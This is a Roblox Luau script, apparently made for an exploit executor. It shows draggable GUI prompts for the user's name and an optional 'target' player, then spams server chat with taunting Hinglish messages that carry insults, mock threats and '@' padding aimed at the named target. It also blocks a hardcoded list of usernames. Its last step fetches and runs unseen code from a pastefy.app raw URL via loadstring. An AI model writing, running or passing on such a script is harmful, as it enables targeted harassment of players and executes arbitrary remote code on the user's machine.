local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

-- OPTIONAL: upload your icon PNG to Roblox, then paste its id here (numbers only).
-- Leave "" to use the built-in drawn icon.
local ICON_ASSET_ID = ""

local tbl = {
	"13_RONNYYY",
	"Duff_LEVI",
	"AADILLZ",
	"Deepak_Y0",
	"nishkarsh7121",
	"Saif_x97",
	"mehu5324",
	"johan06826",
	"your_buttler",
	"SADBIRD19",
	"Wednesday143095",
}

local v1
local v2

local function func()
	local nameLower = string.lower(LocalPlayer.Name)
	local displayLower = string.lower(LocalPlayer.DisplayName)

	for _, v3 in ipairs(tbl) do
		local v4 = string.lower(v3)
		if nameLower == v4 or displayLower == v4 then
			return true
		end
	end

	return false
end

local function func2(arg1, arg2)
	local dragging = false
	local dragStart
	local startPos
	local dragInput

	arg2.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = arg1.Position

			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragging = false
				end
			end)
		end
	end)

	arg2.InputChanged:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			dragInput = input
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if input == dragInput and dragging then
			local delta = input.Position - dragStart
			arg1.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
		end
	end)
end

-- Celestial Godverse icon (sits just above a window, moves with it)
local function createIcon(parent, size)
	size = size or 80

	if ICON_ASSET_ID ~= "" then
		local img = Instance.new("ImageLabel")
		img.Name = "CelestialIcon"
		img.Size = UDim2.new(0, size, 0, size)
		img.Position = UDim2.new(0.5, -size / 2, 0, -size - 8)
		img.BackgroundTransparency = 1
		img.Image = "rbxassetid://" .. ICON_ASSET_ID
		img.ZIndex = 5
		img.Parent = parent
		Instance.new("UICorner", img).CornerRadius = UDim.new(0.22, 0)
		return img
	end

	local icon = Instance.new("Frame")
	icon.Name = "CelestialIcon"
	icon.Size = UDim2.new(0, size, 0, size)
	icon.Position = UDim2.new(0.5, -size / 2, 0, -size - 8)
	icon.BackgroundColor3 = Color3.fromRGB(20, 12, 50)
	icon.BorderSizePixel = 0
	icon.ZIndex = 5
	icon.Parent = parent
	Instance.new("UICorner", icon).CornerRadius = UDim.new(0.22, 0)

	local grad = Instance.new("UIGradient")
	grad.Rotation = 45
	grad.Color = ColorSequence.new(Color3.fromRGB(11, 8, 32), Color3.fromRGB(88, 44, 160))
	grad.Parent = icon

	local stroke = Instance.new("UIStroke")
	stroke.Thickness = 2
	stroke.Color = Color3.fromRGB(183, 156, 255)
	stroke.Transparency = 0.3
	stroke.Parent = icon

	local ring = Instance.new("Frame")
	ring.AnchorPoint = Vector2.new(0.5, 0.5)
	ring.Position = UDim2.new(0.5, 0, 0.55, 0)
	ring.Size = UDim2.new(0.62, 0, 0.62, 0)
	ring.BackgroundColor3 = Color3.fromRGB(26, 16, 70)
	ring.BorderSizePixel = 0
	ring.ZIndex = 6
	ring.Parent = icon
	Instance.new("UICorner", ring).CornerRadius = UDim.new(1, 0)
	local ringStroke = Instance.new("UIStroke")
	ringStroke.Thickness = math.max(3, size / 16)
	ringStroke.Color = Color3.fromRGB(240, 205, 120)
	ringStroke.Parent = ring

	local core = Instance.new("Frame")
	core.AnchorPoint = Vector2.new(0.5, 0.5)
	core.Position = UDim2.new(0.5, 0, 0.5, 0)
	core.Size = UDim2.new(0.38, 0, 0.38, 0)
	core.BackgroundColor3 = Color3.fromRGB(255, 214, 150)
	core.BorderSizePixel = 0
	core.ZIndex = 7
	core.Parent = ring
	Instance.new("UICorner", core).CornerRadius = UDim.new(1, 0)
	local coreGrad = Instance.new("UIGradient")
	coreGrad.Color = ColorSequence.new(Color3.fromRGB(255, 244, 205), Color3.fromRGB(154, 91, 224))
	coreGrad.Rotation = 90
	coreGrad.Parent = core

	local star = Instance.new("TextLabel")
	star.AnchorPoint = Vector2.new(0.5, 0.5)
	star.Position = UDim2.new(0.5, 0, 0.14, 0)
	star.Size = UDim2.new(0.3, 0, 0.3, 0)
	star.BackgroundTransparency = 1
	star.Text = "✦"
	star.TextScaled = true
	star.TextColor3 = Color3.fromRGB(255, 231, 168)
	star.ZIndex = 8
	star.Parent = icon

	for _, x in ipairs({0.14, 0.86}) do
		local crystal = Instance.new("Frame")
		crystal.AnchorPoint = Vector2.new(0.5, 0.5)
		crystal.Position = UDim2.new(x, 0, 0.5, 0)
		crystal.Size = UDim2.new(0.1, 0, 0.1, 0)
		crystal.Rotation = 45
		crystal.BackgroundColor3 = Color3.fromRGB(159, 230, 255)
		crystal.BorderSizePixel = 0
		crystal.ZIndex = 8
		crystal.Parent = icon
	end

	for _, p in ipairs({{0.18, 0.2}, {0.82, 0.22}, {0.2, 0.82}, {0.8, 0.84}}) do
		local dot = Instance.new("Frame")
		dot.AnchorPoint = Vector2.new(0.5, 0.5)
		dot.Position = UDim2.new(p[1], 0, p[2], 0)
		dot.Size = UDim2.new(0, 3, 0, 3)
		dot.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		dot.BorderSizePixel = 0
		dot.ZIndex = 8
		dot.Parent = icon
		Instance.new("UICorner", dot).CornerRadius = UDim.new(1, 0)
	end

	task.spawn(function()
		while icon.Parent do
			coreGrad.Rotation = (coreGrad.Rotation + 3) % 360
			task.wait(0.03)
		end
	end)

	return icon
end

local function func1()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "BlockedGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 360, 0, 170)
	frame.Position = UDim2.new(0.5, -180, 0.5, -85)
	frame.BackgroundColor3 = Color3.fromRGB(25, 10, 10)
	frame.BackgroundTransparency = 0.05
	frame.BorderSizePixel = 0
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 14)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(255, 80, 80)
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, -20, 0, 40)
	textLabel.Position = UDim2.new(0, 10, 0, 12)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "ACCESS DENIED"
	textLabel.TextColor3 = Color3.fromRGB(255, 100, 100)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 22
	textLabel.Parent = frame
	local textLabel1 = Instance.new("TextLabel")
	textLabel1.Size = UDim2.new(1, -30, 0, 80)
	textLabel1.Position = UDim2.new(0, 15, 0, 52)
	textLabel1.BackgroundTransparency = 1

	textLabel1.Text = string.format(
		"HEY %s 💀\nYou are not allowed to use this script.\nCONTACT THE OWNER IF YOU THINK THIS IS A MISTAKE 💀🏴☠️.",
		LocalPlayer.DisplayName
	)

	textLabel1.TextColor3 = Color3.fromRGB(255, 220, 220)
	textLabel1.Font = Enum.Font.Gotham
	textLabel1.TextSize = 16
	textLabel1.TextWrapped = true
	textLabel1.Parent = frame
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 100, 0, 32)
	textButton.Position = UDim2.new(0.5, -50, 1, -42)
	textButton.BackgroundColor3 = Color3.fromRGB(180, 40, 40)
	textButton.Text = "OK"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 16
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 8)

	textButton.MouseButton1Click:Connect(function()
		screenGui:Destroy()
	end)

	func2(frame, textLabel)
end

if func() then
	func1()
	return
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "NameInputGUI"
screenGui.ResetOnSpawn = false
screenGui.Parent = PlayerGui
local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 340, 0, 200)
frame.Position = UDim2.new(0.5, -170, 0.5, -100)
frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
frame.BackgroundTransparency = 0.1
frame.BorderSizePixel = 0
frame.Parent = screenGui
Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
createIcon(frame, 80)
local uIStroke = Instance.new("UIStroke")
uIStroke.Thickness = 2
uIStroke.Color = Color3.fromRGB(100, 200, 255)
uIStroke.Transparency = 0.6
uIStroke.Parent = frame
local textLabel = Instance.new("TextLabel")
textLabel.Size = UDim2.new(1, 0, 0, 76)
textLabel.BackgroundTransparency = 1
textLabel.Text = "ENTER YOUR NAME 💀"
textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
textLabel.Font = Enum.Font.GothamBold
textLabel.TextSize = 22
textLabel.Parent = frame
local textBox = Instance.new("TextBox")
textBox.Size = UDim2.new(1, -40, 0, 50)
textBox.Position = UDim2.new(0, 20, 0, 80)
textBox.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
textBox.Text = LocalPlayer.DisplayName
textBox.PlaceholderText = "Type your name here..."
textBox.TextColor3 = Color3.fromRGB(255, 255, 255)
textBox.Font = Enum.Font.GothamSemibold
textBox.TextSize = 18
textBox.Parent = frame
Instance.new("UICorner", textBox).CornerRadius = UDim.new(0, 10)
local textButton = Instance.new("TextButton")
textButton.Size = UDim2.new(0, 140, 0, 45)
textButton.Position = UDim2.new(0.5, -70, 1, -60)
textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
textButton.Text = "CONFIRM"
textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
textButton.Font = Enum.Font.GothamBold
textButton.TextSize = 18
textButton.Parent = frame
Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)

textButton.MouseEnter:Connect(function()
	textButton.BackgroundColor3 = Color3.fromRGB(100, 200, 255)
end)

textButton.MouseLeave:Connect(function()
	textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
end)

func2(frame, textLabel)

local function func3()
	local trimmed = textBox.Text:gsub("^%s*(.-)%s*$", "%1")
	if trimmed ~= "" then
		v1 = trimmed
		screenGui:Destroy()
		createTargetSelectionGUI()
	end
end

textButton.MouseButton1Click:Connect(func3)

textBox.FocusLost:Connect(function(enterPressed)
	if enterPressed then
		func3()
	end
end)

task.wait(0.3)
textBox:CaptureFocus()

function createTargetSelectionGUI()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "TargetSelectionGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 340, 0, 180)
	frame.Position = UDim2.new(0.5, -170, 0.5, -90)
	frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
	frame.BackgroundTransparency = 0.1
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
	createIcon(frame, 80)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(100, 200, 255)
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, 0, 0, 60)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "DO YOU HAVE A TARGET ?"
	textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 20
	textLabel.Parent = frame
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 140, 0, 50)
	textButton.Position = UDim2.new(0, 30, 0, 80)
	textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
	textButton.Text = "YES"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 18
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)
	local textButton1 = Instance.new("TextButton")
	textButton1.Size = UDim2.new(0, 140, 0, 50)
	textButton1.Position = UDim2.new(1, -160, 0, 80)
	textButton1.BackgroundColor3 = Color3.fromRGB(255, 100, 100)
	textButton1.Text = "NO"
	textButton1.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton1.Font = Enum.Font.GothamBold
	textButton1.TextSize = 18
	textButton1.Parent = frame
	Instance.new("UICorner", textButton1).CornerRadius = UDim.new(0, 10)

	textButton.MouseEnter:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(100, 200, 255)
	end)

	textButton.MouseLeave:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
	end)

	textButton1.MouseEnter:Connect(function()
		textButton1.BackgroundColor3 = Color3.fromRGB(255, 140, 140)
	end)

	textButton1.MouseLeave:Connect(function()
		textButton1.BackgroundColor3 = Color3.fromRGB(255, 100, 100)
	end)

	func2(frame, textLabel)

	textButton1.MouseButton1Click:Connect(function()
		screenGui:Destroy()
		sendMessages(nil)
	end)

	textButton.MouseButton1Click:Connect(function()
		screenGui:Destroy()
		createTargetNameGUI()
	end)
end

function createTargetNameGUI()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "TargetNameInputGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 340, 0, 200)
	frame.Position = UDim2.new(0.5, -170, 0.5, -100)
	frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
	frame.BackgroundTransparency = 0.1
	frame.BorderSizePixel = 0
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
	createIcon(frame, 80)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(100, 200, 255)
	uIStroke.Transparency = 0.6
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, 0, 0, 76)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "ENTER TARGET'S NAME "
	textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 22
	textLabel.Parent = frame
	local textBox = Instance.new("TextBox")
	textBox.Size = UDim2.new(1, -40, 0, 50)
	textBox.Position = UDim2.new(0, 20, 0, 80)
	textBox.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
	textBox.PlaceholderText = "Type target's name..."
	textBox.TextColor3 = Color3.fromRGB(255, 255, 255)
	textBox.Font = Enum.Font.GothamSemibold
	textBox.TextSize = 18
	textBox.Parent = frame
	Instance.new("UICorner", textBox).CornerRadius = UDim.new(0, 10)
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 140, 0, 45)
	textButton.Position = UDim2.new(0.5, -70, 1, -60)
	textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
	textButton.Text = "CONFIRM"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 18
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)

	textButton.MouseEnter:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(100, 200, 255)
	end)

	textButton.MouseLeave:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
	end)

	func2(frame, textLabel)

	local function func()
		local trimmed = textBox.Text:gsub("^%s*(.-)%s*$", "%1")
		if trimmed ~= "" then
			v2 = trimmed
			screenGui:Destroy()
			sendMessages(v2)
		end
	end

	textButton.MouseButton1Click:Connect(func)

	textBox.FocusLost:Connect(function(enterPressed)
		if enterPressed then
			func()
		end
	end)

	task.wait(0.3)
	textBox:CaptureFocus()
end

function sendMessages(arg1)
	local function func(msg)
		local ok, result = pcall(function()
			local TextChatService = game:GetService("TextChatService")
			if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
				local RBXGeneral = TextChatService.TextChannels:FindFirstChild("RBXGeneral")
				if RBXGeneral then
					RBXGeneral:SendAsync(msg)
				else
					game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(msg, "All")
				end
			else
				game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(msg, "All")
			end
		end)
		if not ok then
			warn("Chat error:", result)
		end
	end

	local random = Random.new(tick() * 100000 + LocalPlayer.UserId + os.clock() * 1000)

	local function func1(list)
		return list[random:NextInteger(1, #list)]
	end

	local emojiSet = func1({"👀💅", "😼✨", "💅🔥", "👀💖", "✨😼", "💀", "😎", "🔥", "💀😎", "⚡"})

	local tbl = {
		"SCRIPT BY " .. v1 .. " " .. emojiSet .. " ",
		"LOADED BY " .. v1 .. " " .. emojiSet .. " ",
		"POWERED BY " .. v1 .. " " .. emojiSet .. " ",
		"EXECUTED BY " .. v1 .. " " .. emojiSet .. " ",
	}

	local tbl1 = {
		" > " .. v1 .. " V3 Loaded 💀😎...",
		" > " .. v1 .. " IS HERE 🔥...",
		" > " .. v1 .. " V3 ONLINE 💀...",
		" > " .. v1 .. " JUST DROPPED 😎...",
		" > " .. v1 .. " SYSTEM ACTIVE ⚡...",
	}

	local function func2()
		local p1 = func1(tbl)
		local p2 = func1(tbl1)
		local pad = 180 - #p1 - #p2
		return p1 .. string.rep("@", math.max(pad, 0)) .. p2
	end

	local v3 = func1({
		"AISA HI MERKO " .. v1 .. " NA BOLTA 😏💅..AB AYEGA ASLI MAJA 😼😛 ...",
		"AISA HI MERKO " .. v1 .. " NA BOLTA LADLEE 💅✨... DESTROY MODE ON HOGYA 😼🔥 ",
		v1 .. " V3 LOADED SUCCESSFULLY... AB DEKHO KAISI MASTI CHALEGI 😼💖 ...",
		"KYA BAAT HAI " .. v1 .. " NE LOAD KAR DIYA AUR AB SABKI HALAT KHARAB HOGI 👀💅 ...",
		"BAS " .. v1 .. " AA GAYI AUR POORA SERVER CHANGE HO GAYA ✨😼 ...",
		v1 .. " KI ENTRY HO GAYI... AB TO GAME FULL ON MODE ME CHALEGA 💅🔥 ...",
		"AB HOGI TABAHI BECAUSE " .. v1 .. " V3 FULLY LOADED HO GAYA HAI 😼💅 ...",
		"AB HOGI TABAHI... " .. v1 .. " AA GAYI HAI AUR AB KOI BACH NAHI PAYEGA 👀🔥 ...",
		"TABAHI READY... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI SABKE LIYE 💅💀 ...",
		"AB TO TABAHI HI TABAHI HONE WALI HAI... " .. v1 .. " IS HERE 😼✨ ...",
		"DEKHO " .. v1 .. " AA GAYI... AB HOGI REAL TABAHI SABKE UPAR 🔥💅 ...",
		"AB HOGI REAL TABAHI... " .. v1 .. " V3 ONLINE HO GAYA HAI 👀💖 ...",
		v1 .. " NE LOAD KIYA HAI... AB HOGA COMPLETE DESTROY 😼🔥 ...",
		"GAME OVER FEELING AA RHI HAI... " .. v1 .. " V3 FULLY LOADED 💅💀 ...",
		"AB HOGI TABAHI BECAUSE " .. v1 .. " V3 IS FULLY LOADED AB SABKI MAJA LEGA " .. emojiSet .. "😂...",
		v1 .. " V3 LOADED SUCCESSFULLY... AB TO KHEL BILKUL KHATAM HO GAYA 💀🔥 ...",
		"TABAHI READY HO GAYI HAI... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI AUR AB KOI BHI BACH NAHI PAYEGA IS SERVER ME 💀😂 ...",
		"WARNING : BHAGO BACCHO BECAUSE " .. v1 .. " V3 IS LOADED 💀🥱... JO KARNA THA KAR LIYA AB APKA ABBU A RHA HAI 💀🔥 ...",
		"DEKHO " .. v1 .. " AA GAYA HAI... AB MAZA DOUBLE HO GAYA SABKE LIYE 😎⚡ ...",
		"TABAHI READY... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI AUR AB KOI NAHI BACHEGA 💀😂 ...",
		v1 .. " NE LOAD KIYA HAI... AB SABKO WARNING MILNE WALI HAI 🔥💀 ...",
		"GAME OVER FEELING AA RHI HAI... " .. v1 .. " V3 IS HERE AUR AB SAB KHATAM 😎💀 ...",
		"AB HOGI TABAHI... " .. v1 .. " AA GAYA HAI AUR AB KOI BACH NAHI SAKTA 💀🔥 ...",
		"AB TO FULL TABAHI HONE WALI HAI... " .. v1 .. " V3 LOADED SUCCESSFULLY 😎😂 ...",
		"TABAHI MODE ON HO GAYA HAI... " .. v1 .. " SYSTEM ACTIVE ⚡💀 ...",
		"AB HOGI REAL TABAHI BECAUSE " .. v1 .. " IS HERE AUR AB SABKI HALAT KHARAB 🔥😂 ...",
		"DEKHO BHI... " .. v1 .. " NE LOAD KIYA HAI AB HOGI COMPLETE TABAHI 💀😎 ...",
		"AB HOGI TABAHI HI TABAHI... " .. v1 .. " V3 ONLINE HO GAYA HAI 🔥💀 ...",
		v1 .. " AA GAYA HAI... AB TO TABAHI FIXED HO GAYI HAI 😎⚡ ...",
		"WARNING: " .. v1 .. " V3 LOADED... AB HOGI FULL TABAHI SABKE UPAR 💀😂 ...",
	})

	local v4

	if arg1 then
		-- builds a padded message from a left part and a right part
		local function mk(left, right)
			return function(target)
				local p1 = left
				local p2 = "> " .. target .. right
				local pad = 180 - #p1 - #p2
				return p1 .. string.rep("@", math.max(pad, 0)) .. p2
			end
		end

		v4 = func1({
			mk("SCRIPT BY " .. v1 .. " 😼✨ > ", " BXL TU " .. v1 .. " KO PARESHAN KAREGA 😂💅..."),
			mk("EXECUTD BY " .. v1 .. " 👀💅 > ", " BXL AB DEKH " .. v1 .. " KYA KARTI HAI 😼✨..."),
			mk("LOADED BY " .. v1 .. " 💅🔥 > ", " MX TU " .. v1 .. " SE BACH KE RAHNA 😂💖..."),
			mk("SCRIPT BY " .. v1 .. " ✨😼 > ", " MX BHAG JA AB TO TERI BAARI HAI 👀💅..."),
			mk("SCRIPT BY " .. v1 .. " 😼🔥 > ", " MX KA BACCHA AB BACH KE RAHNA 😂💅..."),
			mk("SCRIPT BY " .. v1 .. " 🔥✨ > ", " MX KA BACCHA AB TERI BAARI AA GAYI 😂😼..."),
			mk("EXECUTED BY " .. v1 .. " 💅💀 > ", " BXL AB RO MAT " .. v1 .. " AA GAYI HAI 😂🔥..."),
			mk("DESTROYED BY " .. v1 .. " 💅🔥 > ", " MX AB BHAG JA WARNA MAR JAEGA 😂✨..."),
			mk("SCRIPT BY " .. v1 .. " 😎 > ", " KA PAPA " .. v1 .. " V3 LOADED 😂" .. emojiSet .. "..."),
			mk("EXECUTED BY " .. v1 .. " 💀🔥 > ", " BXL AB DEKH TERA PAPAAA JII " .. v1 .. " KYA KARTA HAI 😎😂..."),
			mk("LOADED BY " .. v1 .. " ⚡ > ", " TU " .. v1 .. " SE BACH 💀😂..."),
			mk("SCRIPT BY " .. v1 .. " 😎💀 > ", " BETA TERA BHAGNA KA TIME HO GAYA 🔥😂..."),
			mk("SCRIPT BY " .. v1 .. " ⚡💀 > ", " MX KA BACCHA AB TERI BAARI AA GAYI 😂🔥..."),
			mk("EXECUTED BY " .. v1 .. " 💀😎 > ", " BXL AB RO MAT " .. v1 .. " AA GAYA HAI 😂🔥..."),
			mk("DESTROYED BY " .. v1 .. " 🔥💀 > ", " BETA AB BHAG JA WARNA MAR JAEGA 😂😎..."),
			mk("SCRIPT BY " .. v1 .. " 💀🔥 > ", " MX KA BACHA AB TERI BAARI 😂😎..."),
		})(arg1)
	end

	func((func2()))
	task.wait(1)
	func(v3)

	if v4 then
		task.wait(0.8)
		func(v4)
	end

	task.wait(0.5)

	local ok, result = pcall(function()
		return loadstring(game:HttpGet("https://pastefy.app/mhk6A2Co/raw"))()
	end)

	if not ok then
		warn("Loadstring failed:", result)
	end
end
